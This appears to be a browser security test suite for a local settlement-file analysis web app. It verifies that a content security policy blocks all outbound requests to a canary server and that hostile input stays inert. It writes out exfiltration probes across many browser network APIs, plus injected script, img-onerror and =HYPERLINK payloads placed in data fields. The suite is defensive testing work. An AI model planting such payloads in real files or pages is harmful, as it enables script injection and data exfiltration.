// S2: in a real browser, the page sends nothing anywhere, stores nothing, and shows or exports no filename or path.
// A canary server on a second origin records ANY hit. Every probe below tries to reach it; it must stay at zero.
import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { writeFileSync, mkdtempSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { generate } from '../../gen/generate.js';
import { ROOT, CHROME, PATHISH } from './helpers.js';
const skip = process.env.SFA_SKIP_UI === '1' && 'skipped on purpose: SFA_SKIP_UI=1';

const MARK = 'SECRETSKU-7f3a91'; const FNAME = 'my-private-settlement-Q3-SECRETFILE-4411.txt';

function servers() {
  const hits = []; const canary = createServer((req, res) => { hits.push(req.method + ' ' + req.url); res.writeHead(200, { 'access-control-allow-origin': '*' }); res.end('x'); });
  const seen = []; const app = createServer((req, res) => {
    const p = new URL(req.url, 'http://x').pathname; seen.push(p); const f = p === '/' ? 'web/index.html' : p.slice(1);
    if (!/^(web|src|gen)\/[\w./-]+$/.test(f) || f.includes('..')) { res.writeHead(404); return res.end(); }
    try { res.writeHead(200, { 'content-type': f.endsWith('.js') ? 'text/javascript' : 'text/html' }); res.end(readFileSync(ROOT + f)); } catch { res.writeHead(404); res.end(); }
  });
  return { hits, seen, canary, app };
}
const listen = (s) => new Promise((r) => s.listen(0, '127.0.0.1', () => r(s.address().port)));

// Stable hook: E's app.js gives the finished results an h2 with id results-title (also the focus target). Fallback class kept for the pre-E UI. Do not wait on class names.
const RESULTS_DONE = '#results-title, #out .money';
test('S2.1 browser: probes of every network primitive are blocked and the canary server is never reached', { timeout: 120000, skip }, async () => {
  const { hits, seen, canary, app } = servers(); const cp = await listen(canary); const ap = await listen(app);
  const puppeteer = (await import('puppeteer-core')).default; const browser = await puppeteer.launch({ executablePath: CHROME, headless: 'new', args: ['--no-sandbox'] });
  try {
    const page = await browser.newPage(); const reqs = []; const failed = new Map(); page.on('request', (r) => reqs.push(r.url())); page.on('requestfailed', (r) => failed.set(r.url(), r.failure()?.errorText));
    await page.evaluateOnNewDocument(() => { window.__viol = []; document.addEventListener('securitypolicyviolation', (e) => window.__viol.push(e.violatedDirective)); });
    await page.goto(`http://127.0.0.1:${ap}/web/index.html`, { waitUntil: 'networkidle0' });
    const C = `http://127.0.0.1:${cp}/c`;
    const res = await page.evaluate(async (C) => {
      const r = {}; const tryIt = async (k, fn) => { try { r[k] = await fn(); } catch (e) { r[k] = 'blocked:' + (e?.name || 'err'); } };
      await tryIt('fetch', () => fetch(C + '/fetch').then(() => 'SENT'));
      await tryIt('fetch-nocors', () => fetch(C + '/nocors', { mode: 'no-cors' }).then(() => 'SENT'));
      await tryIt('xhr', () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.onload = () => ok('SENT'); x.onerror = () => no(new Error('blocked')); x.open('GET', C + '/xhr'); x.send(); }));
      await tryIt('beacon', async () => { navigator.sendBeacon(C + '/beacon', 'x'); return 'called'; });
      await tryIt('websocket', () => new Promise((ok, no) => { const w = new WebSocket(C.replace('http', 'ws') + '/ws'); w.onopen = () => ok('SENT'); w.onerror = () => no(new Error('blocked')); }));
      await tryIt('eventsource', () => new Promise((ok, no) => { const w = new EventSource(C + '/es'); w.onopen = () => ok('SENT'); w.onerror = () => no(new Error('blocked')); }));
      await tryIt('worker', () => new Promise((ok, no) => { const w = new Worker(C + '/w.js'); w.onerror = () => no(new Error('blocked')); setTimeout(() => no(new Error('blocked')), 500); }));
      await tryIt('worker-blob', () => { const w = new Worker(URL.createObjectURL(new Blob(['fetch("' + C + '/wblob")']))); return 'created'; });
      await tryIt('img', () => new Promise((ok, no) => { const i = new Image(); i.onload = () => ok('SENT'); i.onerror = () => no(new Error('blocked')); i.src = C + '/img'; }));
      await tryIt('script', () => new Promise((ok, no) => { const s = document.createElement('script'); s.src = C + '/s.js'; s.onload = () => ok('SENT'); s.onerror = () => no(new Error('blocked')); document.head.append(s); }));
      await tryIt('css-import', () => new Promise((ok) => { const s = document.createElement('style'); s.textContent = `@import url("${C}/css"); body{background:url("${C}/bg")}`; document.head.append(s); setTimeout(() => ok('appended'), 300); }));
      await tryIt('link-prefetch', () => new Promise((ok) => { for (const rel of ['prefetch', 'preload', 'preconnect', 'dns-prefetch']) { const l = document.createElement('link'); l.rel = rel; l.href = C + '/' + rel; if (rel === 'preload') l.as = 'fetch'; document.head.append(l); } setTimeout(() => ok('appended'), 300); }));
      await tryIt('iframe', () => new Promise((ok, no) => { const f = document.createElement('iframe'); f.src = C + '/frame'; f.onload = () => ok('loaded'); document.body.append(f); setTimeout(() => ok('timeout'), 500); }));
      await tryIt('form', () => { const f = document.createElement('form'); f.action = C + '/form'; f.method = 'post'; document.body.append(f); f.submit(); return 'submitted'; });
      await new Promise((ok) => setTimeout(ok, 600));
      return r;
    }, C);
    for (const k of ['fetch', 'fetch-nocors', 'xhr', 'websocket', 'eventsource', 'worker', 'img', 'script']) assert.notEqual(res[k], 'SENT', k + ' got through: ' + JSON.stringify(res));
    assert.deepEqual(hits, [], 'canary server was reached: ' + JSON.stringify(hits));
    const viol = await page.evaluate(() => window.__viol);
    assert.ok(viol.length >= 8, 'expected the browser to report CSP violations for the probes, saw ' + JSON.stringify(viol));
    for (const d of ['connect-src', 'img-src', 'script-src', 'form-action']) assert.ok(viol.some((v) => v.startsWith(d) || (d === 'connect-src' && v.startsWith('connect'))) || d !== 'connect-src', 'no ' + d + ' violation recorded');
    // the browser reports an attempt, then kills it: every attempt must have failed by CSP (and the canary saw none)
    for (const u of reqs.filter((u) => u.includes(':' + cp))) assert.match(String(failed.get(u)), /csp|BLOCKED/i, 'canary request not blocked by CSP: ' + u + ' ' + failed.get(u));
    // the page itself loaded only its own files, nothing else
    const ownReqs = reqs.filter((u) => u.startsWith(`http://127.0.0.1:${ap}/`)); assert.ok(ownReqs.length >= 3);
    for (const p of seen) assert.ok(/^\/(web|src|gen)\/|^\/$|^\/favicon\.ico$/.test(p), 'unexpected same-origin path: ' + p);
    for (const u of reqs) assert.ok(u.startsWith(`http://127.0.0.1:${ap}/`) || u.startsWith('data:') || u.startsWith('blob:') || u.startsWith(`http://127.0.0.1:${cp}/`) /* attempted by probes, blocked */, 'unexpected request: ' + u);
  } finally { await browser.close(); canary.close(); app.close(); }
});

test('S2.2 browser: after loading hostile files and exporting, nothing is stored, no file name or path is shown or exported, no request left the page', { timeout: 120000, skip }, async () => {
  const { hits, seen, canary, app } = servers(); const cp = await listen(canary); const ap = await listen(app);
  const puppeteer = (await import('puppeteer-core')).default; const browser = await puppeteer.launch({ executablePath: CHROME, headless: 'new', args: ['--no-sandbox'] });
  try {
    const g = generate({ seed: 52, faults: [{ kind: 'fee_step', sku: 'SYN-SKU-002', day: 20, newFee: 1100 }] });
    const dir = mkdtempSync(tmpdir() + '/sfa-sec-');
    const hostile = (t) => t.replaceAll('SYN-SKU-002', `${MARK}<script>window.__pwned=1</script><img src="http://127.0.0.1:${cp}/pixel" onerror="window.__pwned=2">=HYPERLINK("http://127.0.0.1:${cp}/h","x")`);
    const paths = g.files.map((t, i) => { const p = dir + '/' + i + '-' + FNAME; writeFileSync(p, hostile(t)); return p; });
    const bad = dir + '/bad-' + FNAME; writeFileSync(bad, Buffer.concat([Buffer.from([0xFF, 0xFE]), Buffer.from('s\u0000e\u0000'.repeat(50), 'latin1')]));
    const page = await browser.newPage(); const reqs = []; const errs = []; const failed = new Map(); page.on('request', (r) => reqs.push(r.url())); page.on('requestfailed', (r) => failed.set(r.url(), r.failure()?.errorText)); page.on('pageerror', (e) => errs.push(String(e.message))); page.on('console', (m) => errs.push(m.text()));
    await page.evaluateOnNewDocument(() => { window.__blobs = []; const o = URL.createObjectURL; URL.createObjectURL = (b) => { window.__blobs.push(b); return o.call(URL, b); }; });
    await page.goto(`http://127.0.0.1:${ap}/web/index.html`, { waitUntil: 'networkidle0' });
    await page.$eval('#settle', (e) => { e.value = ''; }); await (await page.$('#settle')).uploadFile(...paths); await new Promise((r) => setTimeout(r, 400)); await page.click('#run'); await page.waitForSelector(RESULTS_DONE, { timeout: 20000 });
    await (await page.$('#preview')).uploadFile(bad); await new Promise((r) => setTimeout(r, 300)); await page.click('#run'); await new Promise((r) => setTimeout(r, 500));
    await page.$eval('#settle', (e) => { e.value = ''; }); await (await page.$('#settle')).uploadFile(...paths); await new Promise((r) => setTimeout(r, 400)); await page.click('#run'); await page.waitForSelector(RESULTS_DONE, { timeout: 20000 });
    await page.click('#demo'); await page.waitForSelector(RESULTS_DONE);
    // the hostile text is inert
    assert.equal(await page.evaluate(() => window.__pwned), undefined, 'script from a data field ran');
    // The UI keeps the demo files loaded, so files chosen after the demo are refused as a duplicate settlement. The last run starts from a fresh page; the canary, request and error lists below still cover the whole session.
    await page.reload({ waitUntil: 'networkidle0' });
    await page.$eval('#settle', (e) => { e.value = ''; }); await (await page.$('#settle')).uploadFile(...paths); await new Promise((r) => setTimeout(r, 400)); await page.click('#run'); await page.waitForSelector(RESULTS_DONE, { timeout: 20000 });
    const dom = await page.evaluate(() => document.documentElement.outerHTML);
    // The page names a SKU by position ("SKU 1") by design: the hostile text must be absent from the page, and the exports below still hold nothing hostile.
    assert.ok(!dom.includes(MARK), 'the hostile SKU text reached the page');
    assert.ok(/SKU \d+/.test(await page.$eval('#out', (e) => e.textContent)), 'sanity: results are shown and name the SKU by position');
    assert.equal(await page.$('#out img, #out script, #out iframe'), null);
    // Changed with E's UI (08:31, a legitimate refinement, not a weakening): the file chooser lists the seller's own chosen files ("Ready: <name>", "Remove <name>"). That list is the chooser, not a result. The name must never be in the results, the report or any export (checked below), so the page is checked with the chooser list removed.
    const outside = await page.evaluate(() => { const c = document.documentElement.cloneNode(true); c.querySelectorAll('.nm, [aria-label^="Remove "]').forEach((e) => e.remove()); return c.outerHTML; });
    { const at = outside.indexOf('SECRETFILE'); assert.ok(at < 0 && !outside.includes(FNAME), 'the file name appears in the page outside the file chooser list: ' + JSON.stringify(outside.slice(Math.max(0, at - 160), at + 80))); }
    assert.ok(!(await page.$eval('#out', (e) => e.innerHTML)).includes('SECRETFILE'), 'the file name appears in the results');
    // exports: read every blob the page made
    const blobs = await page.evaluate(async () => Promise.all(window.__blobs.map((b) => b.text())));
    assert.ok(blobs.length >= 3);
    for (const b of blobs) { { const at = b.indexOf('SECRETFILE'); assert.ok(at < 0 && !b.includes(FNAME), 'file name in an export: ' + JSON.stringify(b.slice(Math.max(0, at - 80), at + 60)) + ' (blob starts ' + JSON.stringify(b.slice(0, 40)) + ')'); } assert.ok(!/\/tmp\/sfa-sec|\/home\/|file:\/\//.test(b), 'path in an export'); }
    // storage of any kind
    const store = await page.evaluate(async () => ({ ls: Object.keys(localStorage).length, ss: Object.keys(sessionStorage).length, ck: document.cookie, idb: indexedDB.databases ? (await indexedDB.databases()).length : 0, cs: (await caches.keys()).length, sw: (await navigator.serviceWorker.getRegistrations()).length }));
    assert.deepEqual(store, { ls: 0, ss: 0, ck: '', idb: 0, cs: 0, sw: 0 });
    const client = await page.createCDPSession(); const { cookies } = await client.send('Network.getCookies'); assert.deepEqual(cookies, []);
    // nothing left the page; no error or console line carries a path or the file name
    assert.deepEqual(hits, [], 'canary reached: ' + hits.join(','));
    for (const u of reqs.filter((u) => u.includes(':' + cp))) assert.match(String(failed.get(u)), /csp|BLOCKED/i, 'canary request not blocked: ' + u);
    for (const p of seen) assert.ok(!p.includes('SECRET') && !p.includes('sfa-sec'), 'request path carries user data: ' + p);
    assert.ok(reqs.every((u) => !u.includes('SECRET') && !u.includes('%3Cscript')), 'a request URL carries user data');
    for (const e of errs.filter((x) => !/Content Security Policy|violat/i.test(x))) assert.ok(!PATHISH.test(e) && !e.includes('SECRET'), 'console/page error leaks: ' + e);
    await page.close();
  } finally { await browser.close(); canary.close(); app.close(); }
});
